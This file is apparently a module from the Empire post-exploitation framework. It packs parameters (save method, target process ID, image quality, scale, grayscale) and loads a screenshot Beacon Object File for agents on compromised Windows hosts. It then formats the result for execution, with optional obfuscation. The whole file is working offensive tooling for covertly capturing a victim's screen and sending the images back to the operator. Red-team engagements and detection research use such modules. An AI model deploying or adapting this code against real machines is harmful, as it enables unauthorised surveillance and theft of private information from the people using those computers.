import base64
import ntpath

from empire.server.core.exceptions import ModuleValidationException
from empire.server.core.module_context import ModuleContext
from empire.server.core.module_models import ModuleResult
from empire.server.utils.bof_packer import Packer

# Upstream entry.cpp savemethod values (ScreenshotBOF 4042b77):
#   0 → save to disk, 1 → download file over beacon, 2 → download as screenshot blob.
_SAVE_METHOD_MAP = {"disk": 0, "download": 1, "screenshot": 2}


class Module:
    @staticmethod
    def generate(context: ModuleContext) -> ModuleResult:

        arch = context.params.get("Architecture", "x64").lower()

        filename = context.params.get("Filename", "screenshot.jpg")
        save_method = context.params.get("SaveMethod", "download").strip().lower()
        pid = int(context.params.get("Pid", "0") or "0")
        grayscale_raw = context.params.get("Grayscale", False)
        quality = int(context.params.get("Quality", "80") or "80")
        scale = int(context.params.get("Scale", "100") or "100")

        # Disk mode hands Filename to CreateFileA unchanged, so a relative name
        # resolves against the agent process's working directory, which is
        # often unwritable (e.g. C:\Windows\System32) and fails as a bare
        # "Failed to save JPEG".
        if save_method == "disk" and not ntpath.isabs(filename):
            raise ModuleValidationException(
                "SaveMethod disk needs an absolute Windows path for Filename "
                f"(e.g. C:\\Users\\Public\\screenshot.jpg), got {filename!r}"
            )

        save_method_int = _SAVE_METHOD_MAP.get(save_method, 1)
        grayscale_int = 1 if str(grayscale_raw).lower() in ("true", "1") else 0

        obj_path = context.module.bof.x86 if arch == "x86" else context.module.bof.x64
        bof_data = context.read_source_bytes(obj_path)
        b64_bof_data = base64.b64encode(bof_data).decode("utf-8")

        # Upstream reads the filename with BeaconDataExtract and treats it as char*.
        # Pack ASCII bytes with a trailing NUL so strlen() on the BOF side terminates.
        packer = Packer()
        packer.addbytes(filename.encode("utf-8") + b"\x00")
        packer.addint(save_method_int)
        packer.addint(pid)
        packer.addint(grayscale_int)
        packer.addint(quality)
        packer.addint(scale)

        output = context.main_menu.modulesv2.format_bof_output(
            bof_data_b64=b64_bof_data,
            hex_data=packer.getbuffer_data(),
            agent_language=context.agent_language,
            obfuscate=context.obfuscate,
        )
        if isinstance(output, ModuleResult):
            return output
        return ModuleResult(data=output)
